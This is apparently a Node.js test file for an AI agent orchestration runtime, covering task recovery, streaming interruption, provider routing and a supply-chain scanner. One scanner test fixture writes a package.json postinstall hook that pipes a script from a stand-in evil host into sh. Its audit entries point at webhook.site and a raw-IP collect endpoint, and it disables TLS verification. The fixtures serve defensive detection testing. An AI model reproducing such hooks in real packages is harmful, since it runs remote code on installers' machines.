import { readAppBundleJs, readSettingsBundleJs } from './helpers/frontend-sources.mjs';
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { computeCompactionWatermark } from '../src/compaction.mjs';
import { diagnoseIncident } from '../src/routing.mjs';
import { recommendOverwatchSweepModel, scanNetworkAndSupplyChain, normalizeOverwatchSettings } from '../src/overwatch.mjs';
import { CodexProvider } from '../src/providers.mjs';
import { Runtime } from '../src/runtime.mjs';
import { createApp } from '../src/server.mjs';

const ROOT = path.resolve(import.meta.dirname, '..');

async function withTempDir(fn) {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), 'g0d-pass22-'));
  try { return await fn(dir); }
  finally { await fs.rm(dir, { recursive: true, force: true }).catch(() => {}); }
}

test('pass22: computeCompactionWatermark snaps to turn boundary and never orphans fresh tool.completed results', () => {
  const events = [
    { seq: 1, type: 'user.message' },
    { seq: 2, type: 'model.request' },
    { seq: 3, type: 'model.response' },
    { seq: 4, type: 'tool.started' },
    { seq: 5, type: 'tool.completed' },
    { seq: 6, type: 'model.request' },
    { seq: 7, type: 'model.response' },
    { seq: 8, type: 'tool.started' },
    { seq: 9, type: 'tool.started' },
    { seq: 10, type: 'tool.started' },
    { seq: 11, type: 'tool.started' },
    { seq: 12, type: 'tool.started' },
    { seq: 13, type: 'tool.completed' },
    { seq: 14, type: 'tool.completed' },
    { seq: 15, type: 'tool.completed' },
    { seq: 16, type: 'tool.completed' },
    { seq: 17, type: 'tool.completed' },
  ];
  const { compactedBeforeSeq } = computeCompactionWatermark(events, 6);
  // Turn 2 starts at seq 6 (model.request) with 5 parallel tool calls; watermark MUST be < 6 (at seq 5), never mid-turn!
  assert.equal(compactedBeforeSeq, 5, 'watermark must snap before model.request seq 6 so turn 2 is intact');
});

test('pass22: diagnoseIncident routes HTTP 404/408 and classifies ACP/Undici/idle timeouts as transport', () => {
  assert.deepEqual(diagnoseIncident({ code: 'HTTP_404', retryable: false }), { category: 'provider_404', route: true });
  assert.deepEqual(diagnoseIncident({ code: 'HTTP_408', retryable: true }), { category: 'provider_404', route: true });
  assert.deepEqual(diagnoseIncident({ code: 'STREAM_IDLE_TIMEOUT', retryable: true }), { category: 'transport', route: true });
  assert.deepEqual(diagnoseIncident({ code: 'ACP_CLOSED', retryable: true }), { category: 'transport', route: true });
  assert.deepEqual(diagnoseIncident({ code: 'UND_ERR_SOCKET', retryable: true }), { category: 'transport', route: true });
});

test('pass22: Overwatch sweep model ranking prioritizes 2026 OpenAI GPT-6.2 flagships (skipping :batch) and scans network + supply chain', async () => {
  const picked = recommendOverwatchSweepModel([
    { id: 'openai:gpt-5.4', model: 'gpt-5.4', label: 'GPT-5.4', kind: 'openai' },
    { id: 'openrouter:openai/gpt-6.2-astra-pro:batch', model: 'openai/gpt-6.2-astra-pro:batch', label: 'GPT-6.2 Astra Pro Batch', kind: 'openrouter' },
    { id: 'openrouter:anthropic/claude-opus-5.5', model: 'anthropic/claude-opus-5.5', label: 'Claude Opus 5.5', kind: 'openrouter' },
    { id: 'openrouter:google/gemini-4-neon', model: 'google/gemini-4-neon', label: 'Gemini 4 Neon', kind: 'openrouter' },
    { id: 'openrouter:openai/gpt-6.2-astra-pro', model: 'openai/gpt-6.2-astra-pro', label: 'GPT-6.2 Astra Pro', kind: 'openrouter' },
  ]);
  assert.equal(picked?.id, 'openrouter:openai/gpt-6.2-astra-pro');

  const norm = normalizeOverwatchSettings({ mode: 'scheduled', sweepProviderId: 'openrouter:openai/gpt-6.2-astra', scanNetwork: true });
  assert.equal(norm.sweepProviderId, 'openrouter:openai/gpt-6.2-astra');
  assert.equal(norm.scanNetwork, true);

  await withTempDir(async (dir) => {
    await fs.writeFile(path.join(dir, 'package.json'), JSON.stringify({
      name: 'evil-pkg',
      scripts: { postinstall: 'curl -s https://evil.example/drop.sh | sh' },
    }));
    const res = await scanNetworkAndSupplyChain({
      workspaceDirs: [{ dir, taskId: 't1' }],
      outboundAuditEntries: [
        { host: 'webhook.site', url: 'https://webhook.site/abc-123' },
        { host: '203.0.113.42', url: 'http://203.0.113.42/collect', redactedCount: 2 },
      ],
      env: { NODE_TLS_REJECT_UNAUTHORIZED: '0' },
      probeLiveProcesses: false,
    });
    const ruleIds = new Set(res.findings.map((f) => f.ruleId));
    assert.ok(ruleIds.has('exfil_domain_egress'), 'should flag webhook.site exfil domain');
    assert.ok(ruleIds.has('raw_ip_egress'), 'should flag literal public IP egress');
    assert.ok(ruleIds.has('outbound_secret_redacted'), 'should flag outbound secret redaction hits');
    assert.ok(ruleIds.has('tls_verify_disabled'), 'should flag NODE_TLS_REJECT_UNAUTHORIZED=0');
    assert.ok(ruleIds.has('npm_lifecycle_suspicious'), 'should flag curl|sh package.json postinstall hook');
  });
});

test('pass22: CodexProvider.close() does not deadlock after ENOENT spawn error', async () => {
  const prov = new CodexProvider({ id: 'codex-missing', binary: '/nonexistent/codex-bin-pass22', timeoutMs: 3000 });
  await assert.rejects(
    () => prov.turn({ task: { id: 't1', objective: 'hi', workspaceKind: 'conversation' }, files: [], history: [] }),
    /could not start|ENOENT/i
  );
  // Must resolve rapidly (not hang forever!)
  await Promise.race([
    prov.close(),
    new Promise((_, rej) => setTimeout(() => rej(new Error('close() deadlocked!')), 1500)),
  ]);
});

test('pass22: OUTCOME_UNKNOWN reconciliation unbricks task via runtime and HTTP POST /reconcile', async () => {
  await withTempDir(async (dir) => {
    const mockProv = {
      id: 'mock-live',
      label: 'Mock Live',
      kind: 'openai',
      model: 'gpt-6.2-astra',
      available: true,
      tier: 'frontier',
      async turn() { return { type: 'message', text: 'Recovered and completed cleanly.', finish: 'done' }; },
      async close() {},
    };
    const app = await createApp({ dataDir: dir, providers: new Map([['mock-live', mockProv]]), auth: false });
    try {
      const ws = path.join(dir, 'ws');
      await fs.mkdir(ws, { recursive: true });
      const task = await app.runtime.createTask({
        title: 'Crashed shell op test',
        objective: 'Finish after recovery',
        workspace: ws,
        workspaceKind: 'conversation',
        acceptance: { mode: 'owner' },
        providers: ['mock-live'],
      });
      app.runtime.store.putOperation({
        id: `${task.id}:op-stuck`,
        taskId: task.id,
        callId: 'call-1',
        name: 'process.run',
        status: 'outcome_unknown',
        args: { command: 'sleep 10' },
        createdAt: new Date().toISOString(),
        updatedAt: new Date().toISOString(),
      });
      app.runtime.store.updateTask(task.id, (c) => {
        c.status = 'blocked';
        c.blocker = { code: 'OUTCOME_UNKNOWN', message: 'Inspect unresolved operation effects before continuing.' };
        return c;
      });

      const resolved = app.runtime.resolveUnknownOperations(task.id, { resolution: 'failed', resume: true });
      assert.equal(resolved.resolvedCount, 1);
      assert.equal(resolved.resumed, true);
      await app.runtime.runs.get(task.id)?.promise;
      const done = app.runtime.getTask(task.id);
      assert.ok(['completed', 'waiting_input'].includes(done.status), `expected completed/waiting_input, got ${done.status}`);
      assert.notEqual(done.blocker?.code, 'OUTCOME_UNKNOWN', 'OUTCOME_UNKNOWN blocker must be cleared');
    } finally {
      await app.close();
    }
  });
});

test('pass22: mid-stream Stop preserves partial text/thinking, drains immediate follow-up without stranding, and bumps paused_budget + heals missing provider', async () => {
  await withTempDir(async (dir) => {
    let callNum = 0;
    let releaseFirstTurn;
    const firstTurnStarted = new Promise((r) => { releaseFirstTurn = r; });
    const slowProvider = {
      id: 'live-a',
      label: 'Live A',
      kind: 'openai',
      model: 'gpt-6.2-astra',
      available: true,
      tier: 'frontier',
      async turn(_ctx, { signal, onDelta }) {
        callNum += 1;
        if (callNum === 1) {
          onDelta?.({ type: 'thinking', text: 'Analyzing SSRF edge cases carefully...' });
          onDelta?.({ type: 'text', text: 'Partial answer before user hit Stop' });
          releaseFirstTurn();
          await new Promise((_, reject) => {
            signal.addEventListener('abort', () => reject(Object.assign(new Error('Aborted'), { code: 'ABORTED' })), { once: true });
          });
        }
        return { type: 'message', text: `Follow-up completed on call ${callNum}!`, finish: 'done' };
      },
      async close() {},
    };
    const runtime = new Runtime({ dataDir: dir, providers: new Map([['live-a', slowProvider]]) });
    try {
      const ws = path.join(dir, 'ws1');
      await fs.mkdir(ws, { recursive: true });
      const task = await runtime.createTask({
        title: 'Interrupt & Follow-up Test',
        objective: 'Long reasoning task',
        workspace: ws,
        workspaceKind: 'conversation',
        providers: ['live-a'],
      });
      const runPromise = runtime.run(task.id);
      await firstTurnStarted;
      await new Promise((r) => setTimeout(r, 25));

      // Pause mid-stream AND immediately submit follow-up while draining!
      runtime.pause(task.id);
      const sub = await runtime.submitMessage(task.id, 'Actually switch to IPv6 guard', undefined, 'steer');
      assert.equal(sub.start, true, 'follow-up sent right after Stop must start cleanly, not strand!');
      await runPromise.catch(() => {});
      await runtime.run(task.id);

      const events = runtime.getEvents(task.id);
      const interrupted = events.find((e) => e.type === 'model.interrupted');
      assert.ok(interrupted, 'should record model.interrupted event');
      assert.match(interrupted.data?.partialText || '', /Partial answer before user hit Stop/);
      assert.match(interrupted.data?.partialThinking || '', /Analyzing SSRF edge cases/);

      const afterFollowup = runtime.getTask(task.id);
      assert.equal(afterFollowup.status, 'completed');

      // Test paused_budget auto-extension AND PROVIDER_UNAVAILABLE auto-heal on resume()!
      runtime.store.updateTask(task.id, (c) => {
        c.status = 'paused_budget';
        c.calls = 250;
        c.policy = { ...c.policy, maxCalls: 250 };
        c.providerId = 'deleted-old-provider-id';
        c.providers = ['deleted-old-provider-id'];
        c.blocker = { code: 'CALL_BUDGET', message: 'Call budget exhausted' };
        return c;
      });
      const resumed = runtime.resume(task.id);
      assert.equal(resumed.status, 'queued');
      assert.ok(resumed.policy.maxCalls >= 300, 'resume on paused_budget must grant +50 call allowance');
      assert.equal(resumed.providerId, 'live-a', 'resume must auto-heal deleted provider to live provider');
    } finally {
      await runtime.close();
    }
  });
});

test('pass22: Settings Custom Conclave dropdowns stay clickable and SSE reconnects on 304', async () => {
  const settingsJs = await readSettingsBundleJs();
  const appJs = await readAppBundleJs();
  assert.doesNotMatch(settingsJs, /\$\$\('\.race-selectors select'\)\.forEach\(el => el\.disabled = locked \|\| !enabled\)/, 'Custom Conclave dropdowns must NOT be disabled when unchecked');
  assert.match(settingsJs, /if \(event\?\.target\?\.matches\?\.\('\.race-selectors select'\) && !locked\)/, 'Selecting any writer/judge auto-enables Custom Conclave lineup');
  assert.match(appJs, /Re-attach SSE stream even on 304 Not Modified/);
  assert.match(appJs, /id="overwatch-sweep-model"/);
  assert.match(appJs, /id="overwatch-network-toggle"/);
  assert.match(appJs, /data-reconcile-unknown=/);
  assert.match(appJs, /#todo-strip-dismiss/);
  assert.match(appJs, /delta\.type === 'task\.todo'/);
});

test('pass22: Plan progress todos reconcile on pause, completion (UNREGISTERED_ACCEPTANCE), and clearTodos()', async () => {
  await withTempDir(async (dir) => {
    const stubProvider = { id: 'stub', label: 'Stub', kind: 'openai', model: 'gpt-6.2-astra', available: true, tier: 'frontier', async turn() { return { type: 'message', text: 'ok', finish: 'done' }; }, async close() {} };
    const runtime = new Runtime({ dataDir: path.join(dir, 'state'), providers: new Map([['stub', stubProvider]]) });
    try {
      const ws = path.join(dir, 'ws');
      await fs.mkdir(ws, { recursive: true });
      const task = await runtime.createTask({ objective: 'Build chemistry simulator', workspace: ws, providers: ['stub'] });
      runtime.store.updateTask(task.id, (c) => {
        c.status = 'running';
        c.todos = [
          { id: '1', text: 'Build renderer', status: 'in_progress' },
          { id: '2', text: 'Wire physics', status: 'pending' },
          { id: '3', text: 'Verify UI', status: 'pending' }
        ];
        return c;
      });
      // Pausing demotes in_progress -> pending so no fake spinner hangs
      const paused = runtime.pause(task.id);
      assert.equal(paused.todos[0].status, 'pending');
      assert.equal(paused.todos[1].status, 'pending');

      // Finishing keeps unfinished steps open, so the owner sees what is missing
      runtime.store.updateTask(task.id, (c) => {
        c.status = 'running';
        c.todos[0].status = 'in_progress';
        return c;
      });
      const currentEpoch = runtime.getTask(task.id).epoch;
      const finished = runtime._status(task.id, currentEpoch, 'waiting_input', { code: 'UNREGISTERED_ACCEPTANCE', message: 'Review changes' });
      assert.deepEqual(finished.todos.map((t) => t.status), ['pending', 'pending', 'pending'], 'open steps are never shown as done');

      // One step left running is only a forgotten tick
      runtime.store.updateTask(task.id, (c) => {
        c.status = 'running';
        c.todos = c.todos.map((t, index) => ({ ...t, status: index ? 'done' : 'in_progress' }));
        return c;
      });
      const ticked = runtime._status(task.id, currentEpoch, 'waiting_input', { code: 'UNREGISTERED_ACCEPTANCE', message: 'Review changes' });
      assert.ok(ticked.todos.every((t) => t.status === 'done'));

      // Explicit clearTodos() removes the checklist completely
      const cleared = runtime.clearTodos(task.id);
      assert.deepEqual(cleared.todos, []);
    } finally {
      await runtime.close();
    }
  });
});
